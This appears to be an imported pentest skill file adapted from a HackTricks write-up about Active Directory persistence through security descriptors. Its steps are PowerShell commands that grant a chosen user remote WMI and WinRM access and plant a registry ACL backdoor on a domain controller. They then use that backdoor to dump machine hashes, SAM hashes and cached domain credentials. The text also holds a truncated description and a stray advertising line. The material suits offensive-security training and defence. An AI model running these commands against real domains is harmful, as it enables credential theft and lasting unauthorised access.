---
id: challenge-security-descriptors-137a1f
name: Security Descriptors
description: From the docs: Security Descriptor Definition Language (SDDL) defines the format which is used to describe a security descriptor. SDDL uses ACE strings for DACL and SACL: ace_type;ace_flags;rights;object_guid;inherit_object_guid;account_sid; The security descriptors are used to store the permissions an object has over an object. If you can just make a little change in the security descriptor of an object, you can obtain very interesting privileges over that object without needing to be member of a privileged group. Then, this persistence technique is based on the ability to win every privilege
category: misc
triggers: [security descriptors, general, unknown, security, descriptors]
tools: [strings]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-a5ea07a69186
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Security Descriptors

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-a5ea07a69186.json` (`TECH-E14F7CD839AF6650`)
**Source validation:** `imported`

## When to use

- Security Descriptors
- general
- Unknown

## Steps

### 1. Access to WMI

You can give a user access to execute remotely WMI using this:

```bash
Set-RemoteWMI -UserName student1 -ComputerName dcorp-dc –namespace 'root\cimv2' -Verbose
Set-RemoteWMI -UserName student1 -ComputerName dcorp-dc–namespace 'root\cimv2' -Remove -Verbose #Remove
```

### 2. Access to WinRM

Give access to winrm PS console to a user using this:

```bash
Set-RemotePSRemoting -UserName student1 -ComputerName  -Verbose
Set-RemotePSRemoting -UserName student1 -ComputerName  -Remove #Remove
```

### 3. Remote access to hashes

Access the registry and dump hashes creating a Reg backdoor using DAMP, so you can at any moment retrieve the hash of the computer, the SAM and any cached AD credential in the computer. So, it's very useful to give this permission to a regular user against a Domain Controller computer: Check Silver Tickets to learn how you could use the hash of the computer account of a Domain Controller. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support Hack

```bash
# allows for the remote retrieval of a system's machine and local account hashes, as well as its domain cached credentials.
Add-RemoteRegBackdoor -ComputerName  -Trustee student1 -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the local machine account hash for the specified machine.
Get-RemoteMachineAccountHash -ComputerName  -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the local SAM account hashes for the specified machine.
Get-RemoteLocalAccountHash -ComputerName  -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the domain cached credentials for the specified machine.
Get-RemoteCachedCredential -ComputerName  -Verbose
```

## Placeholders to review

`ACL`, `SAM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
